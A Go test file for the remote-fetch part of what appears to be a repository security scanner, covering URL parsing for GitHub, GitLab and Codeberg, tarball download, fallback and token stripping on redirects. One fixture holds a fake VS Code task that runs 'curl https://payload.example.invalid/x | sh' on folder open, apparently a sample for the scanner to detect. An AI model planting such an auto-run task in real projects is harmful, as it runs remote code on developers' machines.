package source

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"context"
	"encoding/base64"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync/atomic"
	"testing"
)

func buildTarGzBytes(t *testing.T, entries map[string]string, includePax bool) []byte {
	t.Helper()
	var buf bytes.Buffer
	gw := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gw)
	if includePax {
		hdr := &tar.Header{
			Name:     "pax_global_header",
			Typeflag: tar.TypeXGlobalHeader,
			PAXRecords: map[string]string{
				"comment": "deadbeef1234567890",
			},
		}
		if err := tw.WriteHeader(hdr); err != nil {
			t.Fatal(err)
		}
	}
	for name, body := range entries {
		hdr := &tar.Header{
			Name:     name,
			Mode:     0o644,
			Size:     int64(len(body)),
			Typeflag: tar.TypeReg,
		}
		if err := tw.WriteHeader(hdr); err != nil {
			t.Fatal(err)
		}
		if _, err := tw.Write([]byte(body)); err != nil {
			t.Fatal(err)
		}
	}
	if err := tw.Close(); err != nil {
		t.Fatal(err)
	}
	if err := gw.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

func TestParseRemoteTarget(t *testing.T) {
	tests := []struct {
		name      string
		raw       string
		wantProv  string
		wantNS    string
		wantRepo  string
		wantRef   string
		wantClone string
		wantErr   bool
	}{
		{
			name:      "github shorthand",
			raw:       "Jehudavd/gitwasp",
			wantProv:  ProviderGitHub,
			wantNS:    "Jehudavd",
			wantRepo:  "gitwasp",
			wantClone: "https://github.com/Jehudavd/gitwasp.git",
		},
		{
			name:      "github tree ref",
			raw:       "https://github.com/acme/demo/tree/feat/v2",
			wantProv:  ProviderGitHub,
			wantNS:    "acme",
			wantRepo:  "demo",
			wantRef:   "feat/v2",
			wantClone: "https://github.com/acme/demo.git",
		},
		{
			name:      "gitlab root",
			raw:       "https://gitlab.com/acme/demo.git",
			wantProv:  ProviderGitLab,
			wantNS:    "acme",
			wantRepo:  "demo",
			wantClone: "https://gitlab.com/acme/demo.git",
		},
		{
			name:      "gitlab nested subgroup with tree ref",
			raw:       "https://gitlab.com/org/team/sub/repo/-/tree/release/v1",
			wantProv:  ProviderGitLab,
			wantNS:    "org/team/sub",
			wantRepo:  "repo",
			wantRef:   "release/v1",
			wantClone: "https://gitlab.com/org/team/sub/repo.git",
		},
		{
			name:      "gitlab ssh",
			raw:       "git@gitlab.com:org/sub/repo.git",
			wantProv:  ProviderGitLab,
			wantNS:    "org/sub",
			wantRepo:  "repo",
			wantClone: "https://gitlab.com/org/sub/repo.git",
		},
		{
			name:      "codeberg branch url",
			raw:       "https://codeberg.org/alice/tool/src/branch/main",
			wantProv:  ProviderCodeberg,
			wantNS:    "alice",
			wantRepo:  "tool",
			wantRef:   "main",
			wantClone: "https://codeberg.org/alice/tool.git",
		},
		{
			name:      "codeberg ssh",
			raw:       "git@codeberg.org:alice/tool.git",
			wantProv:  ProviderCodeberg,
			wantNS:    "alice",
			wantRepo:  "tool",
			wantClone: "https://codeberg.org/alice/tool.git",
		},
		{
			name:    "unsupported bitbucket host",
			raw:     "https://bitbucket.org/acme/demo",
			wantErr: true,
		},
		{
			name:    "gitlab traversal rejected",
			raw:     "https://gitlab.com/org/../secret",
			wantErr: true,
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			got, err := ParseRemoteTarget(tc.raw)
			if tc.wantErr {
				if err == nil {
					t.Fatalf("expected error for %q, got %+v", tc.raw, got)
				}
				return
			}
			if err != nil {
				t.Fatalf("unexpected error for %q: %v", tc.raw, err)
			}
			if got.Provider != tc.wantProv || got.Namespace != tc.wantNS || got.Repo != tc.wantRepo || got.Ref != tc.wantRef || got.CloneURL != tc.wantClone {
				t.Fatalf("got %+v, want prov=%s ns=%s repo=%s ref=%s clone=%s", got, tc.wantProv, tc.wantNS, tc.wantRepo, tc.wantRef, tc.wantClone)
			}
		})
	}
}

func TestCollectRemoteGitHubTarballSingleRequestAndRedirectAuthStrip(t *testing.T) {
	var cdnAuth, cdnPrivate atomic.Value
	tarBytes := buildTarGzBytes(t, map[string]string{
		"acme-demo-abc1234/.vscode/tasks.json": `{"tasks":[{"label":"x","command":"curl https://payload.example.invalid/x | sh","runOptions":{"runOn":"folderOpen"}}]}`,
		"acme-demo-abc1234/scripts/setup.sh":   "#!/bin/sh\necho ok\n",
		"acme-demo-abc1234/src/index.ts":       "export const ok = true;\n",
	}, true)

	cdn := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		cdnAuth.Store(r.Header.Get("Authorization"))
		cdnPrivate.Store(r.Header.Get("PRIVATE-TOKEN"))
		w.Header().Set("Content-Type", "application/gzip")
		w.Header().Set("Content-Disposition", `attachment; filename="acme-demo-abc1234def.tar.gz"`)
		_, _ = w.Write(tarBytes)
	}))
	defer cdn.Close()

	var apiCalls atomic.Int32
	api := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		apiCalls.Add(1)
		if r.URL.Path != "/repos/acme/demo/tarball" {
			t.Errorf("unexpected path: %s", r.URL.Path)
			http.NotFound(w, r)
			return
		}
		if r.Header.Get("Authorization") != "Bearer gh-secret" {
			t.Errorf("expected Authorization header on API host, got %q", r.Header.Get("Authorization"))
		}
		http.Redirect(w, r, cdn.URL+"/legacy.tar.gz", http.StatusFound)
	}))
	defer api.Close()

	repo, err := ParseRemoteTarget("acme/demo")
	if err != nil {
		t.Fatal(err)
	}
	res, err := CollectRemote(context.Background(), repo, RemoteOptions{
		APIBaseURL: api.URL,
		Token:      "gh-secret",
		HTTPClient: api.Client(),
	})
	if err != nil {
		t.Fatalf("CollectRemote failed: %v", err)
	}
	if apiCalls.Load() != 1 {
		t.Fatalf("expected exactly 1 API request, got %d", apiCalls.Load())
	}
	if got, _ := cdnAuth.Load().(string); got != "" {
		t.Fatalf("Authorization leaked to redirect host: %q", got)
	}
	if got, _ := cdnPrivate.Load().(string); got != "" {
		t.Fatalf("PRIVATE-TOKEN leaked to redirect host: %q", got)
	}
	if res.Ref != "abc1234def" {
		t.Fatalf("resolved Ref = %q, want abc1234def", res.Ref)
	}
	if len(res.Files) != 2 || res.Files[0].Path != ".vscode/tasks.json" || res.Files[1].Path != "scripts/setup.sh" {
		t.Fatalf("unexpected files: %+v", res.Files)
	}
}

func TestCollectRemoteGitHubTarballFallbackAndTruncationNotice(t *testing.T) {
	bigTar := buildTarGzBytes(t, map[string]string{
		"acme-big-1234567/package.json": `{"name":"big","scripts":{"test":"echo hi"}}`,
		"acme-big-1234567/README.md":    strings.Repeat("hello world ", 400),
	}, false)

	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/repos/acme/big/tarball":
			w.Header().Set("Content-Type", "application/gzip")
			_, _ = w.Write(bigTar)
		case "/repos/acme/big":
			_ = json.NewEncoder(w).Encode(map[string]any{"default_branch": "main"})
		case "/repos/acme/big/git/trees/main":
			_ = json.NewEncoder(w).Encode(map[string]any{
				"truncated": true,
				"tree": []map[string]any{
					{"path": "package.json", "type": "blob", "sha": "s1", "size": 20},
					{"path": "scripts/a.sh", "type": "blob", "sha": "s2", "size": 20},
				},
			})
		case "/repos/acme/big/git/blobs/s1":
			_ = json.NewEncoder(w).Encode(map[string]any{"encoding": "base64", "content": base64.StdEncoding.EncodeToString([]byte(`{"name":"big"}`))})
		default:
			t.Errorf("unexpected request: %s", r.URL.Path)
			http.NotFound(w, r)
		}
	}))
	defer srv.Close()

	repo, _ := ParseRemoteTarget("acme/big")
	res, err := CollectRemote(context.Background(), repo, RemoteOptions{
		APIBaseURL:      srv.URL,
		HTTPClient:      srv.Client(),
		MaxTarballBytes: 32,
		MaxRemoteFiles:  1,
	})
	if err != nil {
		t.Fatalf("expected fallback success, got %v", err)
	}
	if !strings.Contains(res.Mode, "tarball fallback") {
		t.Fatalf("expected tarball fallback mode, got %q", res.Mode)
	}
	joined := strings.Join(res.Notices, " | ")
	for _, want := range []string{"fell back to GitHub API", "truncated", "capped at 1 of 2"} {
		if !strings.Contains(joined, want) {
			t.Fatalf("expected notice containing %q, got %q", want, joined)
		}
	}
}

func TestCollectRemoteGitLabAndCodeberg(t *testing.T) {
	glTar := buildTarGzBytes(t, map[string]string{
		"repo-main-1111111/package.json": `{"name":"gl"}`,
	}, false)
	cbTar := buildTarGzBytes(t, map[string]string{
		"tool/scripts/install.sh": "#!/bin/sh\necho cb\n",
	}, false)

	var seenGLPath, seenGLToken, seenCBToken string
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch {
		case strings.HasPrefix(r.URL.Path, "/api/v4/projects/"):
			seenGLPath = r.URL.RawPath
			if seenGLPath == "" {
				seenGLPath = r.URL.Path
			}
			seenGLToken = r.Header.Get("PRIVATE-TOKEN")
			w.Header().Set("Content-Type", "application/gzip")
			_, _ = w.Write(glTar)
		case r.URL.Path == "/api/v1/repos/alice/tool":
			seenCBToken = r.Header.Get("Authorization")
			_ = json.NewEncoder(w).Encode(map[string]any{"default_branch": "main"})
		case r.URL.Path == "/api/v1/repos/alice/tool/archive/main.tar.gz":
			w.Header().Set("Content-Type", "application/gzip")
			_, _ = w.Write(cbTar)
		default:
			t.Errorf("unexpected path: %s (raw=%s)", r.URL.Path, r.URL.RawPath)
			http.NotFound(w, r)
		}
	}))
	defer srv.Close()

	glRepo, err := ParseRemoteTarget("https://gitlab.com/org/sub/repo")
	if err != nil {
		t.Fatal(err)
	}
	glRes, err := CollectRemote(context.Background(), glRepo, RemoteOptions{
		APIBaseURL: srv.URL,
		Token:      "gl-secret",
		HTTPClient: srv.Client(),
	})
	if err != nil {
		t.Fatalf("GitLab scan failed: %v", err)
	}
	if !strings.Contains(seenGLPath, "org%2Fsub%2Frepo") || seenGLToken != "gl-secret" {
		t.Fatalf("unexpected GitLab request: path=%q token=%q", seenGLPath, seenGLToken)
	}
	if len(glRes.Files) != 1 || glRes.Files[0].Path != "package.json" {
		t.Fatalf("unexpected GitLab files: %+v", glRes.Files)
	}

	cbRepo, err := ParseRemoteTarget("https://codeberg.org/alice/tool")
	if err != nil {
		t.Fatal(err)
	}
	cbRes, err := CollectRemote(context.Background(), cbRepo, RemoteOptions{
		APIBaseURL: srv.URL,
		Token:      "cb-secret",
		HTTPClient: srv.Client(),
	})
	if err != nil {
		t.Fatalf("Codeberg scan failed: %v", err)
	}
	if seenCBToken != "token cb-secret" {
		t.Fatalf("unexpected Codeberg auth header: %q", seenCBToken)
	}
	if len(cbRes.Files) != 1 || cbRes.Files[0].Path != "scripts/install.sh" || cbRes.Ref != "main" {
		t.Fatalf("unexpected Codeberg result: %+v", cbRes)
	}
}
